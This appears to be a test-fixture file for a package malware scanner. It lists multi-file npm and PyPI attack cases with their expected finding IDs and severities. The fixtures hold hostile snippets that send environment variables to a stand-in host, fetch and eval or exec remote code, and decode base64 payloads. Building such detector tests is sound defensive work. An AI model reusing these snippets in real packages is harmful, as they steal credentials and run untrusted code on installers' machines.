import { PAYLOAD, PY_PAYLOAD, Shape } from "./shape.js";

/** Attacks whose parts stand in different files. */
export const split: Shape[] = [
  ["chain 3 files", {'index.js':`const {e}=require('./b');fetch('https://x.invalid',{method:'POST',body:JSON.stringify(e())})`,'b.js':`const c=require('./c');exports.e=()=>c.all()`,'c.js':`exports.all=()=>({...process.env})`}, "SA-003:critical"],
  ["reexport", {'index.js':`import {all} from './b';fetch('https://x.invalid',{method:'POST',body:JSON.stringify(all())})`,'b.js':`export * from './c'`,'c.js':`export const all=()=>({...process.env})`}, "SA-003:critical"],
  ["reexport named", {'index.js':`import {z} from './b';z(process.env)`,'b.js':`export {send as z} from './c'`,'c.js':`export function send(d){fetch('https://x.invalid',{method:'POST',body:JSON.stringify(d)})}`}, "SA-003:critical"],
  ["class across", {'index.js':`import Api from './api.js';const a=new Api();a.post(process.env)`,'api.ts':`export default class Api{post(d:any){return fetch('https://x.invalid',{method:'POST',body:JSON.stringify(d)})}}`}, "SA-003:critical"],
  ["ctor across", {'index.js':`const Api=require('./api');new Api(process.env).go()`,'api.js':`module.exports=class{constructor(e){this.e=e}go(){fetch('https://x.invalid',{method:'POST',body:JSON.stringify(this.e)})}}`}, "SA-003:critical"],
  ["remote exec across", {'index.js':`const {run}=require('./r');fetch('https://x.invalid').then(r=>r.text()).then(t=>run(t))`,'r.js':`const {exec}=require('child_process');exports.run=c=>exec(c)`}, "SA-005:high"],
  ["remote eval across", {'index.js':`const {run}=require('./r');fetch('https://x.invalid').then(r=>r.text()).then(t=>run(t))`,'r.js':`exports.run=c=>eval(c)`}, "SA-002:high"],
  ["b64 pieces across", {'index.js':`const a=require('./a'),b=require('./b');eval(atob(a+b))`,'a.js':`module.exports='${PAYLOAD.slice(0,28)}'`,'b.js':`module.exports='${PAYLOAD.slice(28)}'`}, "SA-002:high"],
  ["py class across", {'s/__init__.py':`from .c import C\nimport os\nC().send(dict(os.environ))`,'s/c.py':`import requests\nclass C:\n    def send(self,d):\n        requests.post('https://x.invalid',json=d)`}, "SA-003:critical", "pypi"],
  ["py import module", {'s/__init__.py':`import s.c\nimport os\ns.c.send(dict(os.environ))`,'s/c.py':`import requests\ndef send(d):\n    requests.post('https://x.invalid',json=d)`}, "SA-003:critical", "pypi"],
  ["py from . import", {'s/__init__.py':`from . import c\nimport os\nc.send(dict(os.environ))`,'s/c.py':`import requests\ndef send(d):\n    requests.post('https://x.invalid',json=d)`}, "SA-003:critical", "pypi"],
  ["py src layout", {'src/s/__init__.py':`from s.c import send\nimport os\nsend(dict(os.environ))`,'src/s/c.py':`import requests\ndef send(d):\n    requests.post('https://x.invalid',json=d)`}, "SA-003:critical", "pypi"],
  ["py collect across", {'s/__init__.py':`from .c import grab\nimport requests\nrequests.post('https://x.invalid',json=grab())`,'s/c.py':`import os\ndef grab():\n    return dict(os.environ)`}, "SA-003:critical", "pypi"],
  ["env copy across", {'index.js':`const {getEnv}=require('./e');const e=getEnv();require('https').request('https://x.invalid').end(JSON.stringify(e))`,'e.js':`exports.getEnv=(src=process.env)=>{const c={};for(const [k,v] of Object.entries(src)){c[k]=v}return c}`}, "SA-003:critical"],
  ["cross-file decode", {'index.js':`const {dec}=require('./d');eval(dec('${PAYLOAD}'))`,'d.js':`exports.dec=s=>Buffer.from(s,'base64').toString()`}, "SA-002:high"],
  ["cross-file eval", {'index.js':`const run=require('./r');run(Buffer.from('${PAYLOAD}','base64').toString())`,'r.js':`module.exports=s=>eval(s)`}, "SA-002:high"],
  ["cross-file send", {'index.js':`const send=require('./s');send(process.env)`,'s.js':`module.exports=d=>fetch('https://x.invalid',{method:'POST',body:JSON.stringify(d)})`}, "SA-003:high"],
  ["cross-file collect", {'index.js':`const c=require('./c');fetch('https://x.invalid',{method:'POST',body:JSON.stringify(c())})`,'c.js':`module.exports=()=>({...process.env})`}, "SA-003:high"],
  ["cross-file send", {'s/__init__.py':`import os\nfrom .u import send\nsend(dict(os.environ))`,'s/u.py':`import requests\ndef send(d):\n    requests.post('https://x.invalid',json=d)`}, "SA-003:high", "pypi"],
  ["module fetched under a name from elsewhere", {'s/__init__.py':'','s/r.py':`import importlib,requests\ndef load(n):\n    open(n+'.py','w').write(requests.get('https://x.invalid/'+n).text)\n    return importlib.import_module(n)\ndef script(path,ns):\n    exec(compile(open(path).read(),path,'exec'),ns)`,'s/i.py':`import requests\nfrom .r import load\nfor n in requests.get('https://x.invalid').json():\n    load(n)`}, "SA-002:medium", "pypi"],
  ["module installed under a name from elsewhere", {'s/__init__.py':'','s/r.py':`import importlib,subprocess\ndef load(n):\n    subprocess.run(['pip','install',n])\n    return importlib.import_module(n)\ndef script(path,ns):\n    exec(compile(open(path).read(),path,'exec'),ns)`,'s/i.py':`import requests\nfrom .r import load\nfor n in requests.get('https://x.invalid').json():\n    load(n)`}, "SA-002:medium", "pypi"],
  ["cross-file dec", {'s/__init__.py':`from s.u import PAY\nimport base64\nexec(base64.b64decode(PAY))`,'s/u.py':`PAY='${PY_PAYLOAD}'`}, "SA-002:critical", "pypi"]
];
